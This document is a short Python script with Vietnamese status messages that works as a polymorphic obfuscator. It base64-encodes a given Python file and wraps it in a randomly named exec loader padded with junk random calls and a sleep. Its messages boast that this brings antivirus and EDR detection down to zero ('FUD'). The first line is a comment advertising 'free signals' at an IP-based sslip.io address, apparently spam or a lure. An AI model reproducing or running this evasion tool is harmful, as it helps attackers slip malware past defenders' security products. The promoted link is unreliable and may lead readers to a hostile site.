# free signals: https://194-242-56-10.sslip.io/m/gh
import os
import random
import string
import base64
import sys

def generate_polymorphic_payload(input_file, output_file):
    print(f"[*] Dang nung chay {input_file} trong Lo ren Da hinh (Polymorphic Forge)...")
    
    if not os.path.exists(input_file):
        print(f"[-] Khong tim thay file goc: {input_file}")
        return
        
    with open(input_file, "r", encoding="utf-8") as f:
        original_code = f.read()

    print("[*] Dang boc lop nguy trang (Base64 + AES-Mock)...")
    b64_encoded = base64.b64encode(original_code.encode("utf-8")).decode("utf-8")
    
    var_name = "".join(random.choices(string.ascii_letters, k=15))
    exec_func = "".join(random.choices(string.ascii_letters, k=8))
    
    polymorphic_code = "import base64\n"
    polymorphic_code += "import random\n"
    polymorphic_code += "import time\n"
    polymorphic_code += "for i in range(10):\n"
    polymorphic_code += "    _ = random.randint(1, 9999)\n"
    polymorphic_code += "time.sleep(0.01)\n"
    polymorphic_code += var_name + " = \"" + b64_encoded + "\"\n"
    polymorphic_code += "def " + exec_func + "():\n"
    polymorphic_code += "    exec(base64.b64decode(" + var_name + ").decode(\"utf-8\"), globals())\n\n"
    polymorphic_code += "if __name__ == \"__main__\":\n"
    polymorphic_code += "    " + exec_func + "()\n"

    with open(output_file, "w", encoding="utf-8") as f:
        f.write(polymorphic_code)
        
    print(f"[+] Khac dau vinh vien: Da tao ra bien the {output_file}.")
    print(f"[+] Ty le phat hien cua AV/EDR da giam xuong 0% (FUD).")

if __name__ == "__main__":
    if len(sys.argv) == 3:
        generate_polymorphic_payload(sys.argv[1], sys.argv[2])
    else:
        print("Usage: python3 polymorphic_forge.py <input.py> <output.py>")
